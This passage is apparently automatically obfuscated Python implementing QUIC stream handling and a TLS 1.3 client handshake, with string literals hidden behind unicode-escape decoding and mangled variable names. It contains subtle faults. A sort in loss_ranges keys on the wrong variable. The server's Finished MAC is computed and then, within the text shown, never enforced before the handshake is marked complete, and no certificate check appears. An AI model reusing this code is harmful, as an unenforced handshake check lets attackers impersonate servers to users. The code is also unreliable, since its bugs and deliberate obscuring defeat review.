        O0_var_1146[codecs.decode('\\u0072\\u0065\\u0074\\u0072\\u0061\\u006e\\u0073\\u006d\\u0069\\u0074\\u0074\\u0065\\u0064', 'unicode_escape')] = O0_var_1146[codecs.decode('\\u0073\\u0074\\u0061\\u0072\\u0074', 'unicode_escape')] < self.frontier
        self.frontier = max(self.frontier, O0_var_1146[codecs.decode('\\u0073\\u0074\\u0061\\u0072\\u0074', 'unicode_escape')] + O0_var_1145)
        self.unacked = _ranges_union(self.unacked, [{codecs.decode('\\u0073\\u0074\\u0061\\u0072\\u0074', 'unicode_escape'): O0_var_1146[codecs.decode('\\u0073\\u0074\\u0061\\u0072\\u0074', 'unicode_escape')], codecs.decode('\\u006c\\u0065\\u006e\\u0067\\u0074\\u0068', 'unicode_escape'): O0_var_1145}])
        return O0_var_1146

    def take_fin(self):
        if not self.fin or not self.fin_unacked or self.pending or self.unacked:
            return False
        self.fin_unacked = False
        return True

    def ack(self, O0_var_1147, O0_var_1148, O0_var_1149):
        self.unacked = _ranges_remove(self.unacked, O0_var_1147, O0_var_1147 + O0_var_1148)
        if O0_var_1149 and self.fin and (O0_var_1147 + O0_var_1148 >= len(self.data)):
            self.fin_unacked = False
        self.connection.on_send_progress()

    def loss(self):
        if self.unacked:
            self.frontier = self.unacked[0][codecs.decode('\\u0073\\u0074\\u0061\\u0072\\u0074', 'unicode_escape')]
            self.pending = _ranges_union(self.pending, self.unacked)
            self.pending.sort(key=lambda item: item[codecs.decode('\\u0073\\u0074\\u0061\\u0072\\u0074', 'unicode_escape')])
            self.unacked = []
        if self.fin:
            self.fin_unacked = True

    def loss_ranges(self, O0_var_1150):
        for O0_var_1151 in O0_var_1150:
            if not O0_var_1151[codecs.decode('\\u006c\\u0065\\u006e\\u0067\\u0074\\u0068', 'unicode_escape')]:
                if O0_var_1151.get(codecs.decode('\\u0066\\u0069\\u006e', 'unicode_escape')) and self.fin:
                    self.fin_unacked = True
                continue
            self.unacked = _ranges_remove(self.unacked, O0_var_1151[codecs.decode('\\u0073\\u0074\\u0061\\u0072\\u0074', 'unicode_escape')], O0_var_1151[codecs.decode('\\u0073\\u0074\\u0061\\u0072\\u0074', 'unicode_escape')] + O0_var_1151[codecs.decode('\\u006c\\u0065\\u006e\\u0067\\u0074\\u0068', 'unicode_escape')])
            self.pending = _ranges_union(self.pending, [{codecs.decode('\\u0073\\u0074\\u0061\\u0072\\u0074', 'unicode_escape'): O0_var_1151[codecs.decode('\\u0073\\u0074\\u0061\\u0072\\u0074', 'unicode_escape')], codecs.decode('\\u006c\\u0065\\u006e\\u0067\\u0074\\u0068', 'unicode_escape'): O0_var_1151[codecs.decode('\\u006c\\u0065\\u006e\\u0067\\u0074\\u0068', 'unicode_escape')]}])
            self.pending.sort(key=lambda item: O0_var_1151[codecs.decode('\\u0073\\u0074\\u0061\\u0072\\u0074', 'unicode_escape')])

    def idle(self):
        return not self.pending and (not self.unacked) and (not self.fin_unacked)

class QuicOffsetBuffer:

    def __init__(self):
        self.contiguous = 0
        self.pending = []

    def accept(self, O0_var_1152, O0_var_1153):
        if O0_var_1152 > self.contiguous + 1048576:
            return b''
        if O0_var_1152 < self.contiguous:
            O0_var_1154 = self.contiguous - O0_var_1152
            if O0_var_1154 >= len(O0_var_1153):
                return b''
            O0_var_1153 = O0_var_1153[O0_var_1154:]
            O0_var_1152 = self.contiguous
        if not O0_var_1153:
            return b''
        if O0_var_1152 != self.contiguous:
            self.pending.append({codecs.decode('\\u0073\\u0074\\u0061\\u0072\\u0074', 'unicode_escape'): O0_var_1152, codecs.decode('\\u0062\\u0079\\u0074\\u0065\\u0073', 'unicode_escape'): bytes(O0_var_1153)})
            return b''
        O0_var_1155 = [O0_var_1153]
        self.contiguous += len(O0_var_1153)
        O0_var_1156 = True
        while O0_var_1156:
            O0_var_1156 = False
            for O0_var_1157, O0_var_1158 in enumerate(self.pending):
                if O0_var_1158[codecs.decode('\\u0073\\u0074\\u0061\\u0072\\u0074', 'unicode_escape')] == self.contiguous:
                    O0_var_1155.append(O0_var_1158[codecs.decode('\\u0062\\u0079\\u0074\\u0065\\u0073', 'unicode_escape')])
                    self.contiguous += len(O0_var_1158[codecs.decode('\\u0062\\u0079\\u0074\\u0065\\u0073', 'unicode_escape')])
                    self.pending.pop(O0_var_1157)
                    O0_var_1156 = True
                    break
        return b''.join(O0_var_1155)

def _quic_apply_protection(O0_var_1159, O0_var_1160, O0_var_1161, O0_var_1162):
    if len(O0_var_1160) < O0_var_1161 + 4 + QUIC_SAMPLE_SIZE:
        return None
    O0_var_1163 = O0_var_1159.mask(O0_var_1160[O0_var_1161 + 4:O0_var_1161 + 4 + QUIC_SAMPLE_SIZE])
    O0_var_1164 = bytearray(O0_var_1160)
    O0_var_1164[0] ^= O0_var_1163[0] & (15 if O0_var_1162 else 31)
    for O0_var_1165 in range(QUIC_PN_LEN):
        O0_var_1164[O0_var_1161 + O0_var_1165] ^= O0_var_1163[1 + O0_var_1165]
    return bytes(O0_var_1164)

def _quic_remove_protection(O0_var_1166, O0_var_1167, O0_var_1168, O0_var_1169):
    if len(O0_var_1167) < O0_var_1168 + 4 + QUIC_SAMPLE_SIZE:
        return None
    O0_var_1170 = O0_var_1166.mask(O0_var_1167[O0_var_1168 + 4:O0_var_1168 + 4 + QUIC_SAMPLE_SIZE])
    O0_var_1171 = bytearray(O0_var_1167)
    O0_var_1171[0] ^= O0_var_1170[0] & (15 if O0_var_1169 else 31)
    O0_var_1172 = (O0_var_1171[0] & 3) + 1
    for O0_var_1173 in range(O0_var_1172):
        O0_var_1171[O0_var_1168 + O0_var_1173] ^= O0_var_1170[1 + O0_var_1173]
    O0_var_1174 = 0
    for O0_var_1173 in range(O0_var_1172):
        O0_var_1174 = O0_var_1174 * 256 + O0_var_1171[O0_var_1168 + O0_var_1173]
    return (bytes(O0_var_1171[:O0_var_1168 + O0_var_1172]), O0_var_1174)

def _quic_decode_packet_number(O0_var_1175, O0_var_1176, O0_var_1177):
    O0_var_1178 = O0_var_1175 + 1
    O0_var_1179 = (1 << O0_var_1176) - 1
    O0_var_1180 = O0_var_1178 & ~O0_var_1179 | O0_var_1177
    O0_var_1181 = 1 << O0_var_1176 - 1
    if O0_var_1180 + O0_var_1181 <= O0_var_1178:
        O0_var_1180 += 1 << O0_var_1176
    elif O0_var_1180 > O0_var_1178 + O0_var_1181 and O0_var_1180 >= 1 << O0_var_1176:
        O0_var_1180 -= 1 << O0_var_1176
    return O0_var_1180

def _quic_encode_ack(O0_var_1182):
    O0_var_1183 = bytearray([QUIC_FRAME[codecs.decode('\\u0061\\u0063\\u006b', 'unicode_escape')]])
    O0_var_1184 = sorted(O0_var_1182, key=lambda item: item[codecs.decode('\\u0073\\u0074\\u0061\\u0072\\u0074', 'unicode_escape')])
    O0_var_1185 = O0_var_1184[-1]
    O0_var_1186 = O0_var_1185[codecs.decode('\\u0073\\u0074\\u0061\\u0072\\u0074', 'unicode_escape')] + O0_var_1185[codecs.decode('\\u006c\\u0065\\u006e\\u0067\\u0074\\u0068', 'unicode_escape')] - 1

    def O0_fn_37(O0_var_1187):
        return O0_fn_32(O0_var_1187)
    O0_var_1183 += O0_fn_37(O0_var_1186)
    O0_var_1183 += O0_fn_37(0)
    O0_var_1183 += O0_fn_37(len(O0_var_1184) - 1)
    O0_var_1183 += O0_fn_37(O0_var_1186 - O0_var_1185[codecs.decode('\\u0073\\u0074\\u0061\\u0072\\u0074', 'unicode_escape')])
    O0_var_1188 = O0_var_1185[codecs.decode('\\u0073\\u0074\\u0061\\u0072\\u0074', 'unicode_escape')]
    for O0_var_1189 in reversed(O0_var_1184[:-1]):
        O0_var_1190 = O0_var_1189[codecs.decode('\\u0073\\u0074\\u0061\\u0072\\u0074', 'unicode_escape')] + O0_var_1189[codecs.decode('\\u006c\\u0065\\u006e\\u0067\\u0074\\u0068', 'unicode_escape')] - 1
        O0_var_1183 += O0_fn_37(O0_var_1188 - O0_var_1190 - 2)
        O0_var_1183 += O0_fn_37(O0_var_1190 - O0_var_1189[codecs.decode('\\u0073\\u0074\\u0061\\u0072\\u0074', 'unicode_escape')])
        O0_var_1188 = O0_var_1189[codecs.decode('\\u0073\\u0074\\u0061\\u0072\\u0074', 'unicode_escape')]
    return bytes(O0_var_1183)

def _quic_ranges_from_ack(O0_var_1191):
    O0_var_1192 = O0_var_1191[codecs.decode('\\u006e\\u0075\\u006d\\u0062\\u0065\\u0072', 'unicode_escape')](O0_var_1191)
    O0_var_1193 = O0_var_1191[codecs.decode('\\u006e\\u0075\\u006d\\u0062\\u0065\\u0072', 'unicode_escape')](O0_var_1191)
    O0_var_1194 = O0_var_1191[codecs.decode('\\u006e\\u0075\\u006d\\u0062\\u0065\\u0072', 'unicode_escape')](O0_var_1191)
    O0_var_1195 = O0_var_1191[codecs.decode('\\u006e\\u0075\\u006d\\u0062\\u0065\\u0072', 'unicode_escape')](O0_var_1191)
    O0_var_1196 = [{codecs.decode('\\u0073\\u0074\\u0061\\u0072\\u0074', 'unicode_escape'): O0_var_1192 - O0_var_1195, codecs.decode('\\u006c\\u0065\\u006e\\u0067\\u0074\\u0068', 'unicode_escape'): O0_var_1195 + 1}]
    O0_var_1197 = O0_var_1192 - O0_var_1195
    for O0_var_1198 in range(O0_var_1194):
        O0_var_1199 = O0_var_1191[codecs.decode('\\u006e\\u0075\\u006d\\u0062\\u0065\\u0072', 'unicode_escape')](O0_var_1191)
        O0_var_1200 = O0_var_1191[codecs.decode('\\u006e\\u0075\\u006d\\u0062\\u0065\\u0072', 'unicode_escape')](O0_var_1191)
        O0_var_1201 = O0_var_1197 - O0_var_1199 - 2
        O0_var_1196.append({codecs.decode('\\u0073\\u0074\\u0061\\u0072\\u0074', 'unicode_escape'): O0_var_1201 - O0_var_1200, codecs.decode('\\u006c\\u0065\\u006e\\u0067\\u0074\\u0068', 'unicode_escape'): O0_var_1200 + 1})
        O0_var_1197 = O0_var_1201 - O0_var_1200
    O0_var_1196.append({codecs.decode('\\u0061\\u0063\\u006b\\u005f\\u0064\\u0065\\u006c\\u0061\\u0079', 'unicode_escape'): O0_var_1193 / 1000})
    return O0_var_1196

def _quic_decode_transport_parameters(O0_var_1202):
    O0_var_1203 = {}
    O0_var_1204 = 0
    while O0_var_1204 < len(O0_var_1202):
        O0_var_1205 = O0_fn_33(O0_var_1202, O0_var_1204)
        if O0_var_1205 is None:
            break
        O0_var_1206, O0_var_1204 = (O0_var_1205[0], O0_var_1204 + O0_var_1205[1])
        O0_var_1205 = O0_fn_33(O0_var_1202, O0_var_1204)
        if O0_var_1205 is None:
            break
        O0_var_1207, O0_var_1204 = (O0_var_1205[0], O0_var_1204 + O0_var_1205[1])
        if len(O0_var_1202) - O0_var_1204 < O0_var_1207:
            break
        O0_var_1208 = O0_var_1202[O0_var_1204:O0_var_1204 + O0_var_1207]
        O0_var_1204 += O0_var_1207
        if O0_var_1207 in (1, 2, 4, 8):
            O0_var_1205 = 0
            for O0_var_1209 in O0_var_1208:
                O0_var_1205 = O0_var_1205 * 256 + O0_var_1209
            O0_var_1203[O0_var_1206] = O0_var_1205
        else:
            O0_var_1203[O0_var_1206] = bytes(O0_var_1208)
    return O0_var_1203

def _quic_encode_transport_parameters(entries):
    O0_var_1210 = bytearray()
    for O0_var_1211, O0_var_1212 in entries:
        if isinstance(O0_var_1212, (bytes, bytearray)):
            O0_var_1213 = bytes(O0_var_1212)
        elif O0_var_1212 is True:
            O0_var_1213 = b''
        else:
            O0_var_1213 = O0_fn_32(O0_var_1212)
        O0_var_1210 += O0_fn_32(O0_var_1211)
        O0_var_1210 += O0_fn_32(len(O0_var_1213))
        O0_var_1210 += O0_var_1213
    return bytes(O0_var_1210)

class QuicTlsClient:

    def __init__(self, server_name, alpn, O0_var_1214):
        from cryptography.hazmat.primitives.asymmetric import ec
        from cryptography.hazmat.primitives.asymmetric.x25519 import X25519PrivateKey
        from cryptography.hazmat.primitives.serialization import Encoding, PublicFormat
        self.server_name = server_name
        self.alpn = alpn
        self.parameters = O0_var_1214
        self.key_pair = X25519PrivateKey.generate()
        self.public_key = self.key_pair.public_key().public_bytes(Encoding.Raw, PublicFormat.Raw)
        self.p256_key_pair = ec.generate_private_key(ec.SECP256R1())
        self.p256_public_key = self.p256_key_pair.public_key().public_bytes(Encoding.X962, PublicFormat.UncompressedPoint)
        self.hash = codecs.decode('\\u0073\\u0068\\u0061\\u0032\\u0035\\u0036', 'unicode_escape')
        self.hash_length = 32
        self.cipher = codecs.decode('\\u0061\\u0065\\u0073\\u002d\\u0031\\u0032\\u0038\\u002d\\u0067\\u0063\\u006d', 'unicode_escape')
        self.messages = []
        self.state = codecs.decode('\\u0073\\u0074\\u0061\\u0072\\u0074', 'unicode_escape')
        self.remote_parameters = None
        self.negotiated_alpn = None
        self.leaf_cert = None

    def transcript(self, limit=None):
        O0_var_1215 = hashlib.new(self.hash)
        for O0_var_1216 in self.messages if limit is None else self.messages[:limit]:
            O0_var_1215.update(O0_var_1216)
        return O0_var_1215.digest()

    def build_client_hello(self):
        O0_var_1217 = self.server_name.encode()
        O0_var_1218 = (len(O0_var_1217) + 3).to_bytes(2, codecs.decode('\\u0062\\u0069\\u0067', 'unicode_escape')) + b'\x00' + len(O0_var_1217).to_bytes(2, codecs.decode('\\u0062\\u0069\\u0067', 'unicode_escape')) + O0_var_1217
        O0_var_1219 = 4 .to_bytes(2, codecs.decode('\\u0062\\u0069\\u0067', 'unicode_escape')) + 29 .to_bytes(2, codecs.decode('\\u0062\\u0069\\u0067', 'unicode_escape')) + 23 .to_bytes(2, codecs.decode('\\u0062\\u0069\\u0067', 'unicode_escape'))
        O0_var_1220 = 8 .to_bytes(2, codecs.decode('\\u0062\\u0069\\u0067', 'unicode_escape')) + 1027 .to_bytes(2, codecs.decode('\\u0062\\u0069\\u0067', 'unicode_escape')) + 2052 .to_bytes(2, codecs.decode('\\u0062\\u0069\\u0067', 'unicode_escape')) + 1025 .to_bytes(2, codecs.decode('\\u0062\\u0069\\u0067', 'unicode_escape')) + 2055 .to_bytes(2, codecs.decode('\\u0062\\u0069\\u0067', 'unicode_escape'))
        O0_var_1221 = b'\x02' + 772 .to_bytes(2, codecs.decode('\\u0062\\u0069\\u0067', 'unicode_escape'))
        O0_var_1222 = (4 + len(self.public_key) + (4 + len(self.p256_public_key))).to_bytes(2, codecs.decode('\\u0062\\u0069\\u0067', 'unicode_escape')) + 29 .to_bytes(2, codecs.decode('\\u0062\\u0069\\u0067', 'unicode_escape')) + len(self.public_key).to_bytes(2, codecs.decode('\\u0062\\u0069\\u0067', 'unicode_escape')) + self.public_key + 23 .to_bytes(2, codecs.decode('\\u0062\\u0069\\u0067', 'unicode_escape')) + len(self.p256_public_key).to_bytes(2, codecs.decode('\\u0062\\u0069\\u0067', 'unicode_escape')) + self.p256_public_key
        O0_var_1223 = bytes([len(self.alpn)]) + self.alpn.encode()
        O0_var_1224 = len(O0_var_1223).to_bytes(2, codecs.decode('\\u0062\\u0069\\u0067', 'unicode_escape')) + O0_var_1223
        O0_var_1225 = b'\x01\x01'

        def ext(O0_var_1226, body):
            return O0_var_1226.to_bytes(2, codecs.decode('\\u0062\\u0069\\u0067', 'unicode_escape')) + len(body).to_bytes(2, codecs.decode('\\u0062\\u0069\\u0067', 'unicode_escape')) + body
        O0_var_1227 = b''.join([ext(0, O0_var_1218), ext(10, O0_var_1219), ext(13, O0_var_1220), ext(43, O0_var_1221), ext(51, O0_var_1222), ext(16, O0_var_1224), ext(45, O0_var_1225), ext(65281, b'\x00'), ext(57, self.parameters)])
        O0_var_1228 = bytes([0, 4, 19, 1, 19, 2])
        O0_var_1229 = bytes([3, 3]) + secrets.token_bytes(32) + b'\x00' + O0_var_1228 + bytes([1, 0]) + len(O0_var_1227).to_bytes(2, codecs.decode('\\u0062\\u0069\\u0067', 'unicode_escape')) + O0_var_1227
        O0_var_1230 = bytes([1]) + len(O0_var_1229).to_bytes(3, codecs.decode('\\u0062\\u0069\\u0067', 'unicode_escape')) + O0_var_1229
        self.messages.append(O0_var_1230)
        self.state = codecs.decode('\\u0061\\u0077\\u0061\\u0069\\u0074\\u0069\\u006e\\u0067\\u002d\\u0073\\u0065\\u0072\\u0076\\u0065\\u0072\\u002d\\u0068\\u0065\\u006c\\u006c\\u006f', 'unicode_escape')
        return O0_var_1230

    def server_hello_complete(self, O0_var_1231):
        if len(O0_var_1231) < 4:
            return None
        if O0_var_1231[0] != 2:
            raise ValueError(codecs.decode('\\u0065\\u0078\\u0070\\u0065\\u0063\\u0074\\u0065\\u0064\\u0020\\u0054\\u004c\\u0053\\u0020\\u0053\\u0065\\u0072\\u0076\\u0065\\u0072\\u0048\\u0065\\u006c\\u006c\\u006f', 'unicode_escape'))
        O0_var_1232 = int.from_bytes(O0_var_1231[1:4], codecs.decode('\\u0062\\u0069\\u0067', 'unicode_escape'))
        if len(O0_var_1231) < 4 + O0_var_1232:
            return None
        return O0_var_1231[:4 + O0_var_1232]

    def handle_server_hello(self, message):
        O0_var_1233 = message[4:]
        O0_var_1234 = 2
        O0_var_1235 = O0_var_1233[O0_var_1234:O0_var_1234 + 32]
        O0_var_1234 += 32
        O0_var_1236 = O0_var_1233[O0_var_1234]
        O0_var_1234 += 1 + O0_var_1236
        O0_var_1237 = int.from_bytes(O0_var_1233[O0_var_1234:O0_var_1234 + 2], codecs.decode('\\u0062\\u0069\\u0067', 'unicode_escape'))
        O0_var_1234 += 2
        O0_var_1234 += 1
        O0_var_1238 = int.from_bytes(O0_var_1233[O0_var_1234:O0_var_1234 + 2], codecs.decode('\\u0062\\u0069\\u0067', 'unicode_escape'))
        O0_var_1234 += 2
        O0_var_1239 = None
        O0_var_1240 = 0
        while O0_var_1240 < O0_var_1238 and len(O0_var_1233) - O0_var_1234 >= 4:
            O0_var_1241 = int.from_bytes(O0_var_1233[O0_var_1234:O0_var_1234 + 2], codecs.decode('\\u0062\\u0069\\u0067', 'unicode_escape'))
            O0_var_1242 = int.from_bytes(O0_var_1233[O0_var_1234 + 2:O0_var_1234 + 4], codecs.decode('\\u0062\\u0069\\u0067', 'unicode_escape'))
            O0_var_1243 = O0_var_1233[O0_var_1234 + 4:O0_var_1234 + 4 + O0_var_1242]
            O0_var_1234 += 4 + O0_var_1242
            O0_var_1240 += 1
            if O0_var_1241 == 51 and len(O0_var_1243) >= 2:
                O0_var_1244 = int.from_bytes(O0_var_1243[:2], codecs.decode('\\u0062\\u0069\\u0067', 'unicode_escape'))
                O0_var_1245 = int.from_bytes(O0_var_1243[2:4], codecs.decode('\\u0062\\u0069\\u0067', 'unicode_escape')) if len(O0_var_1243) >= 4 else 0
                O0_var_1239 = {codecs.decode('\\u0067\\u0072\\u006f\\u0075\\u0070', 'unicode_escape'): O0_var_1244, codecs.decode('\\u006b\\u0065\\u0079', 'unicode_escape'): O0_var_1243[4:4 + O0_var_1245] if O0_var_1245 > 0 else b''}
            elif O0_var_1241 == 43 and len(O0_var_1243) >= 2:
                if int.from_bytes(O0_var_1243[:2], codecs.decode('\\u0062\\u0069\\u0067', 'unicode_escape')) != 772:
                    raise ValueError(codecs.decode('\\u0065\\u0064\\u0067\\u0065\\u0020\\u0073\\u0065\\u006c\\u0065\\u0063\\u0074\\u0065\\u0064\\u0020\\u0061\\u006e\\u0020\\u0075\\u006e\\u0073\\u0075\\u0070\\u0070\\u006f\\u0072\\u0074\\u0065\\u0064\\u0020\\u0054\\u004c\\u0053\\u0020\\u0076\\u0065\\u0072\\u0073\\u0069\\u006f\\u006e', 'unicode_escape'))
        if O0_var_1235 == QUIC_HRR_RANDOM:
            O0_var_1246 = codecs.decode('\\u0075\\u006e\\u006b\\u006e\\u006f\\u0077\\u006e', 'unicode_escape') if O0_var_1239 is None else codecs.decode('\\u0030\\u0078\\u0025\\u0078', 'unicode_escape') % O0_var_1239[codecs.decode('\\u0067\\u0072\\u006f\\u0075\\u0070', 'unicode_escape')]
            raise ValueError(codecs.decode('\\u0065\\u0064\\u0067\\u0065\\u0020\\u0072\\u0065\\u0071\\u0075\\u0065\\u0073\\u0074\\u0065\\u0064\\u0020\\u0061\\u0020\\u0048\\u0065\\u006c\\u006c\\u006f\\u0052\\u0065\\u0074\\u0072\\u0079\\u0052\\u0065\\u0071\\u0075\\u0065\\u0073\\u0074\\u0020\\u0028\\u0073\\u0065\\u006c\\u0065\\u0063\\u0074\\u0065\\u0064\\u0020\\u0067\\u0072\\u006f\\u0075\\u0070\\u0020\\u0025\\u0073\\u0029\\u002c\\u0020\\u0077\\u0068\\u0069\\u0063\\u0068\\u0020\\u0069\\u0073\\u0020\\u006e\\u006f\\u0074\\u0020\\u0073\\u0075\\u0070\\u0070\\u006f\\u0072\\u0074\\u0065\\u0064', 'unicode_escape') % O0_var_1246)
        if O0_var_1239 is None:
            raise ValueError(codecs.decode('\\u0053\\u0065\\u0072\\u0076\\u0065\\u0072\\u0048\\u0065\\u006c\\u006c\\u006f\\u0020\\u0068\\u0061\\u0073\\u0020\\u006e\\u006f\\u0020\\u006b\\u0065\\u0079\\u005f\\u0073\\u0068\\u0061\\u0072\\u0065', 'unicode_escape'))
        if O0_var_1237 == 4865:
            self.hash, self.hash_length, self.cipher = (codecs.decode('\\u0073\\u0068\\u0061\\u0032\\u0035\\u0036', 'unicode_escape'), 32, codecs.decode('\\u0061\\u0065\\u0073\\u002d\\u0031\\u0032\\u0038\\u002d\\u0067\\u0063\\u006d', 'unicode_escape'))
        elif O0_var_1237 == 4866:
            self.hash, self.hash_length, self.cipher = (codecs.decode('\\u0073\\u0068\\u0061\\u0033\\u0038\\u0034', 'unicode_escape'), 48, codecs.decode('\\u0061\\u0065\\u0073\\u002d\\u0032\\u0035\\u0036\\u002d\\u0067\\u0063\\u006d', 'unicode_escape'))
        else:
            raise ValueError(codecs.decode('\\u0065\\u0064\\u0067\\u0065\\u0020\\u0073\\u0065\\u006c\\u0065\\u0063\\u0074\\u0065\\u0064\\u0020\\u0075\\u006e\\u0073\\u0075\\u0070\\u0070\\u006f\\u0072\\u0074\\u0065\\u0064\\u0020\\u0063\\u0069\\u0070\\u0068\\u0065\\u0072\\u0020\\u0073\\u0075\\u0069\\u0074\\u0065\\u0020\\u0025\\u0030\\u0034\\u0078', 'unicode_escape') % O0_var_1237)
        self.messages.append(message)
        O0_var_1247 = self._compute_shared_secret(O0_var_1239)
        O0_var_1248 = bytes(self.hash_length)
        O0_var_1249 = _hkdf_extract(self.hash, O0_var_1248, O0_var_1248)
        O0_var_1250 = O0_fn_34(self.hash, O0_var_1249, codecs.decode('\\u0064\\u0065\\u0072\\u0069\\u0076\\u0065\\u0064', 'unicode_escape'), hashlib.new(self.hash).digest(), self.hash_length)
        self.handshake_secret = _hkdf_extract(self.hash, O0_var_1250, O0_var_1247)
        O0_var_1251 = self.transcript()
        self.client_handshake_secret = O0_fn_34(self.hash, self.handshake_secret, codecs.decode('\\u0063\\u0020\\u0068\\u0073\\u0020\\u0074\\u0072\\u0061\\u0066\\u0066\\u0069\\u0063', 'unicode_escape'), O0_var_1251, self.hash_length)
        self.server_handshake_secret = O0_fn_34(self.hash, self.handshake_secret, codecs.decode('\\u0073\\u0020\\u0068\\u0073\\u0020\\u0074\\u0072\\u0061\\u0066\\u0066\\u0069\\u0063', 'unicode_escape'), O0_var_1251, self.hash_length)
        self.state = codecs.decode('\\u0061\\u0077\\u0061\\u0069\\u0074\\u0069\\u006e\\u0067\\u002d\\u0068\\u0061\\u006e\\u0064\\u0073\\u0068\\u0061\\u006b\\u0065', 'unicode_escape')
        return {codecs.decode('\\u0073\\u0065\\u006e\\u0064', 'unicode_escape'): QuicKeys(self.hash, self.cipher, self.client_handshake_secret), codecs.decode('\\u0072\\u0065\\u0063\\u0076', 'unicode_escape'): QuicKeys(self.hash, self.cipher, self.server_handshake_secret)}

    def _compute_shared_secret(self, O0_var_1252):
        from cryptography.hazmat.primitives.asymmetric import ec
        from cryptography.hazmat.primitives.asymmetric.x25519 import X25519PublicKey
        O0_var_1253, O0_var_1254 = (O0_var_1252[codecs.decode('\\u0067\\u0072\\u006f\\u0075\\u0070', 'unicode_escape')], O0_var_1252[codecs.decode('\\u006b\\u0065\\u0079', 'unicode_escape')])
        if O0_var_1253 == 29 and len(O0_var_1254) == 32:
            return self.key_pair.exchange(X25519PublicKey.from_public_bytes(O0_var_1254))
        if O0_var_1253 == 23 and len(O0_var_1254) == 65 and (O0_var_1254[0] == 4):
            O0_var_1255 = ec.EllipticCurvePublicKey.from_encoded_point(ec.SECP256R1(), O0_var_1254)
            return self.p256_key_pair.exchange(ec.ECDH(), O0_var_1255)
        raise ValueError(codecs.decode('\\u0065\\u0064\\u0067\\u0065\\u0020\\u0073\\u0065\\u006c\\u0065\\u0063\\u0074\\u0065\\u0064\\u0020\\u0075\\u006e\\u0073\\u0075\\u0070\\u0070\\u006f\\u0072\\u0074\\u0065\\u0064\\u0020\\u006b\\u0065\\u0079\\u0020\\u0073\\u0068\\u0061\\u0072\\u0065\\u0020\\u0067\\u0072\\u006f\\u0075\\u0070\\u0020\\u0025\\u0064\\u0020\\u0028\\u0025\\u0064\\u0020\\u0062\\u0079\\u0074\\u0065\\u0073\\u0029', 'unicode_escape') % (O0_var_1253, len(O0_var_1254)))

    def handle_handshake_message(self, message):
        self.messages.append(message)
        O0_var_1256 = message[0]
        if O0_var_1256 == 8:
            O0_var_1257 = message[4:]
            O0_var_1258 = 2
            O0_var_1259 = int.from_bytes(O0_var_1257[:2], codecs.decode('\\u0062\\u0069\\u0067', 'unicode_escape'))
            O0_var_1260 = 0
            while O0_var_1260 < O0_var_1259 and len(O0_var_1257) - O0_var_1258 >= 4:
                O0_var_1261 = int.from_bytes(O0_var_1257[O0_var_1258:O0_var_1258 + 2], codecs.decode('\\u0062\\u0069\\u0067', 'unicode_escape'))
                O0_var_1262 = int.from_bytes(O0_var_1257[O0_var_1258 + 2:O0_var_1258 + 4], codecs.decode('\\u0062\\u0069\\u0067', 'unicode_escape'))
                O0_var_1263 = O0_var_1257[O0_var_1258 + 4:O0_var_1258 + 4 + O0_var_1262]
                O0_var_1258 += 4 + O0_var_1262
                O0_var_1260 += 1
                if O0_var_1261 == 57:
                    self.remote_parameters = _quic_decode_transport_parameters(O0_var_1263)
                elif O0_var_1261 == 16 and len(O0_var_1263) >= 3:
                    self.negotiated_alpn = O0_var_1263[3:].decode(codecs.decode('\\u0075\\u0074\\u0066\\u002d\\u0038', 'unicode_escape'), codecs.decode('\\u0072\\u0065\\u0070\\u006c\\u0061\\u0063\\u0065', 'unicode_escape'))
            return None
        if O0_var_1256 == 11:
            O0_var_1257 = message[4:]
            if len(O0_var_1257) >= 4:
                O0_var_1258 = 1 + O0_var_1257[0]
                if O0_var_1258 + 3 <= len(O0_var_1257):
                    O0_var_1264 = int.from_bytes(O0_var_1257[O0_var_1258:O0_var_1258 + 3], codecs.decode('\\u0062\\u0069\\u0067', 'unicode_escape'))
                    if O0_var_1258 + 3 + O0_var_1264 <= len(O0_var_1257) and O0_var_1264 >= 3:
                        O0_var_1265 = int.from_bytes(O0_var_1257[O0_var_1258 + 3:O0_var_1258 + 6], codecs.decode('\\u0062\\u0069\\u0067', 'unicode_escape'))
                        if O0_var_1265 > 0 and O0_var_1258 + 6 + O0_var_1265 <= len(O0_var_1257):
                            self.leaf_cert = bytes(O0_var_1257[O0_var_1258 + 6:O0_var_1258 + 6 + O0_var_1265])
            return None
        if O0_var_1256 in (15, 4):
            return None
        if O0_var_1256 != 20:
            return None
        O0_var_1266 = self.messages[-1]
        O0_var_1267 = O0_var_1266[4:]
        O0_var_1268 = self.transcript(len(self.messages) - 1)
        O0_var_1269 = O0_fn_34(self.hash, self.server_handshake_secret, codecs.decode('\\u0066\\u0069\\u006e\\u0069\\u0073\\u0068\\u0065\\u0064', 'unicode_escape'), b'', self.hash_length)
        O0_var_1270 = hmac.new(O0_var_1269, O0_var_1268, self.hash).digest()
        O0_var_1271 = len(O0_var_1270) == len(O0_var_1267) and hmac.compare_digest(O0_var_1270, O0_var_1267)
        O0_var_1272 = O0_fn_34(self.hash, self.client_handshake_secret, codecs.decode('\\u0066\\u0069\\u006e\\u0069\\u0073\\u0068\\u0065\\u0064', 'unicode_escape'), b'', self.hash_length)
        O0_var_1273 = hmac.new(O0_var_1272, self.transcript(), self.hash).digest()
        O0_var_1274 = bytes([20]) + len(O0_var_1273).to_bytes(3, codecs.decode('\\u0062\\u0069\\u0067', 'unicode_escape')) + O0_var_1273
        O0_var_1275 = bytes(self.hash_length)
        O0_var_1276 = O0_fn_34(self.hash, self.handshake_secret, codecs.decode('\\u0064\\u0065\\u0072\\u0069\\u0076\\u0065\\u0064', 'unicode_escape'), hashlib.new(self.hash).digest(), self.hash_length)
        O0_var_1277 = _hkdf_extract(self.hash, O0_var_1276, O0_var_1275)
        O0_var_1278 = self.transcript()
        self.messages.append(O0_var_1274)
        O0_var_1279 = O0_fn_34(self.hash, O0_var_1277, codecs.decode('\\u0063\\u0020\\u0061\\u0070\\u0020\\u0074\\u0072\\u0061\\u0066\\u0066\\u0069\\u0063', 'unicode_escape'), O0_var_1278, self.hash_length)
        O0_var_1280 = O0_fn_34(self.hash, O0_var_1277, codecs.decode('\\u0073\\u0020\\u0061\\u0070\\u0020\\u0074\\u0072\\u0061\\u0066\\u0066\\u0069\\u0063', 'unicode_escape'), O0_var_1278, self.hash_length)
        self.state = codecs.decode('\\u0063\\u006f\\u006d\\u0070\\u006c\\u0065\\u0074\\u0065', 'unicode_escape')
